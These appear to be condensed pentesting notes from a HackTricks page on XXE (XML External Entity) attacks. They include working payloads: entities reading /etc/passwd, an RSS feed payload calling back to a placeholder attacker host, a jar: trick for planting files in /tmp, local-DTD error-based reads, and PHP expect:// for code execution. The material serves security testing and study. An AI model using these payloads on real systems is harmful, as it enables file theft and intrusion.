# HackTricks - XXE - XEE - XML External Entity
Source: https://hacktricks.wiki/en/pentesting-web/xxe-xee-xml-external-entity.html
Scraped: 2026-11-29 (distilled; overlaps PortSwigger/PATT - captured distinctive items)

## New entity / detection basics
Internal `<!ENTITY ex "Doe">`; external `<!ENTITY ex SYSTEM "file:///etc/passwd">`. Many engines (Xerces2, libxml2) covered re: default hardening.

## jar: protocol (Java-only) - file access inside PKZIP + upload trick
`jar:` accesses a file inside a PKZIP archive (.zip/.jar), local or remote:
```
jar:file:///var/myarchive.zip!/file.txt
jar:https://download.host.com/myarchive.zip!/file.txt
```
Super useful to abuse XXE via system DTD files inside archives.
Process when fetching a remote jar: (1) HTTP GET the zip; (2) stored temporarily (e.g. /tmp/...); (3) extracted; (4) target file read; (5) temp files deleted.
Attack: interrupt at step 2 by keeping the connection open indefinitely while serving the archive -> the downloaded file stays in /tmp under attacker control (GoSecure xxe-workshop slow_http_server.py / slowserver.jar). This enables writing a controlled file to the server's filesystem (bridge to other upload-based exploits / deserialization).

## RSS / Atom format XXE
XML feeds are a valid injection surface. OOB callback:
```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE title [ <!ELEMENT title ANY ><!ENTITY xxe SYSTEM "http://<AttackIP>/rssXXE" >]>
<rss version="2.0"><channel><title>XXE Test Blog</title>...<item><title>&xxe;</title>...</item></channel></rss>
```
File read: same with `<!ENTITY xxe SYSTEM "file:///etc/passwd">` referenced in `<title>`.

## Error-based via system DTD (local DTD reuse)
Confirmed: redefine an entity in a known local DTD (e.g. fontconfig fonts.dtd `%constant`) to run the file/eval/error chain; error output (via HTTP) reflects file content - combining OOB + error-based.

## Other surfaces / wrappers noted
- PHP wrappers: php://filter base64, expect:// (RCE).
- Office (DOCX/XLSX/PPTX) and PDF metadata parsing, SVG, SAML - all XML surfaces.
- XInclude (DOCTYPE not controllable).
- Content-Type switching; UTF encoding bypasses.
- data:, netdoc: (Java) schemes.

## References it cites
GoSecure xxe-workshop (jar/write-xxe), local DTD lists, SAML XXE writeups.
